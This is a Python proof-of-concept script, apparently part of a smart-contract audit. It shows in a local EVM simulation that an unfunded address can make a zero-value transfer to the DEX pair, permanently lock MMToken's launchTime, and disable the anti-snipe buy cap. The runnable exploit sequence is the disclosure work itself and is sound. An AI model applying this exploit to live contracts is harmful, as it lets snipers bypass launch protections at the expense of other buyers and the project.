"""
Fork PoC for F-1: unprivileged, permanent seizure of MMToken.launchTime.

Deploys the ACTUAL compiled MMToken bytecode into a revm EVM (cancun) and proves,
executably, that a zero-value / zero-balance wallet can stamp launchTime, and that
this permanently disables the anti-snipe buy cap. Nothing is argued; every claim is
an assertion against real EVM state.
"""
from pyrevm import EVM, BlockEnv
from eth_utils import keccak, to_checksum_address
from eth_abi import encode, decode
from compile import compile_mmtoken

BC, ABI = compile_mmtoken()

def addr(n): return to_checksum_address("0x" + f"{n:040x}")
OWNER  = addr(0x1001)   # deployer = owner = full-supply holder (fee-exempt)
ATTACK = addr(0xdead1)  # unprivileged EOA: never funded, never whitelisted
PAIR   = addr(0x9a12)   # registered DEX pair
NFT    = addr(0xf001)   # fee recipients (set so slippage tax is realistic)
OP     = addr(0xf002)
BUYER  = addr(0xb0b)    # a would-be sniper (also non-whitelisted)

ONE = 10**18
def sel(sig): return keccak(text=sig)[:4]

def cd(sig, types, args): return sel(sig) + (encode(types, args) if types else b"")

# map 4-byte selector -> custom error name, so reverts read as their Solidity error
ERRS = {keccak(text=e["name"]+"("+",".join(i["type"] for i in e["inputs"])+")")[:4].hex(): e["name"]
        for e in ABI if e.get("type") == "error"}

class Revert(Exception): pass

def _named(err):
    s = str(err)
    for h, name in ERRS.items():
        if h in s:
            return name
    return s

def new_evm(ts):
    evm = EVM(spec_id="CANCUN")
    evm.set_balance(OWNER, 10**24)
    evm.set_balance(ATTACK, 10**18)  # just gas money; never any MM
    evm.set_block_env(BlockEnv(number=1, timestamp=ts))
    return evm

def warp(evm, ts):
    evm.set_block_env(BlockEnv(number=1, timestamp=ts))

def call(evm, caller, to, sig, types=None, args=None, value=0):
    try:
        return evm.message_call(caller, to, calldata=cd(sig, types or [], args or []), value=value)
    except RuntimeError as e:
        raise Revert(_named(e)) from None

READER = addr(0x5EAD)  # EOA used only to make view calls (EIP-3607: caller must be codeless)
def view_u256(evm, to, sig, types=None, args=None):
    out = evm.message_call(READER, to, calldata=cd(sig, types or [], args or []))
    return int.from_bytes(out, "big")

def deploy(evm, ts):
    # constructor(name, symbol, nftFeeRecipient, operationFeeRecipient)
    args = encode(["string","string","address","address"], ["MM Token","MM", NFT, OP])
    code = bytes.fromhex(BC) + args
    return evm.deploy(OWNER, code)

def setup(evm, mm):
    call(evm, OWNER, mm, "setPair(address,bool)", ["address","bool"], [PAIR, True])
    # one restriction phase: 3600s window, per-address cap 1,000,000 MM
    call(evm, OWNER, mm, "setTiers(uint256[],uint256[])", ["uint256[]","uint256[]"],
         [[3600], [1_000_000*ONE]])

T0 = 1_000_000_000
CAP = 1_000_000 * ONE
BUY = 5_000_000 * ONE  # attacker attempts 5x the per-address cap

print("="*72)
print("CONTROL — honest launch, restriction window active, non-whitelisted buy")
print("="*72)
evm = new_evm(T0); mm = deploy(evm, T0); setup(evm, mm)
# owner seeds liquidity -> this legitimately stamps launchTime = T0
call(evm, OWNER, mm, "transfer(address,uint256)", ["address","uint256"], [PAIR, 50_000_000*ONE])
lt = view_u256(evm, mm, "launchTime()")
print(f"  launchTime after honest LP add: {lt}  (== T0: {lt==T0})")
warp(evm, T0 + 10)  # 10s in, window is [T0, T0+3600)
try:
    call(evm, PAIR, mm, "transfer(address,uint256)", ["address","uint256"], [ATTACK, BUY])
    print("  UNEXPECTED: non-whitelisted buy succeeded")
except Revert as e:
    print(f"  non-whitelisted buy blocked as designed -> {e.args[0]}()")
bal = view_u256(evm, mm, "balanceOf(address)", ["address"], [ATTACK])
print(f"  attacker MM balance: {bal//ONE:,}")
assert bal == 0, "control must leave attacker with nothing"

print()
print("="*72)
print("EXPLOIT — F-1: zero-value transfer seizes launchTime, cap permanently off")
print("="*72)
evm = new_evm(T0); mm = deploy(evm, T0); setup(evm, mm)
lt0 = view_u256(evm, mm, "launchTime()")
abal = view_u256(evm, mm, "balanceOf(address)", ["address"], [ATTACK])
print(f"  before: launchTime={lt0}, attacker MM balance={abal}  (unfunded, unprivileged)")
assert lt0 == 0 and abal == 0

# THE ATTACK: a single zero-value transfer to the registered pair, from a 0-balance EOA
r = evm.message_call(ATTACK, mm, calldata=cd("transfer(address,uint256)", ["address","uint256"], [PAIR, 0]))
res = evm.result
print(f"  attacker transfer(PAIR, 0): success={res.is_success}, gas_used={res.gas_used:,}")
assert res.is_success, "zero-value seizure tx must succeed"
lt1 = view_u256(evm, mm, "launchTime()")
print(f"  launchTime after attack: {lt1}  (== T0: {lt1==T0}, was 0)")
assert lt1 == T0 and lt1 != 0, "launchTime must be seized to attacker's timestamp"

# permanence: owner can never correct it
try:
    call(evm, OWNER, mm, "setLaunchTime(uint256)", ["uint256"], [T0 + 5_000_000])
    print("  UNEXPECTED: owner re-set launchTime")
except Revert as e:
    print(f"  owner setLaunchTime now permanently reverts -> {e.args[0]}()")

# consequence: window elapses with nothing to buy; real launch happens with cap disabled
warp(evm, T0 + 3601)  # just past restrictionPeriod
call(evm, OWNER, mm, "transfer(address,uint256)", ["address","uint256"], [PAIR, 50_000_000*ONE])  # real LP add
lt2 = view_u256(evm, mm, "launchTime()")
print(f"  launchTime after REAL LP add (T0+3601): {lt2}  (unchanged, not re-stamped: {lt2==T0})")
assert lt2 == T0
warp(evm, T0 + 3602)
call(evm, PAIR, mm, "transfer(address,uint256)", ["address","uint256"], [ATTACK, BUY])  # non-whitelisted buy
bal = view_u256(evm, mm, "balanceOf(address)", ["address"], [ATTACK])
print(f"  non-whitelisted attacker bought {BUY//ONE:,} MM gross; received net: {bal//ONE:,} MM")
print(f"  per-address cap was: {CAP//ONE:,} MM  ->  cap exceeded by {bal/CAP:.2f}x")
assert bal > CAP, "exploit must let a non-whitelisted buyer exceed the per-address cap"

print()
print("RESULT: both assertions hold. Control blocks the buy (NotWhitelisted);")
print("        exploit seizes launchTime for ~%s gas at zero capital and nukes the cap." % f"{res.gas_used:,}")
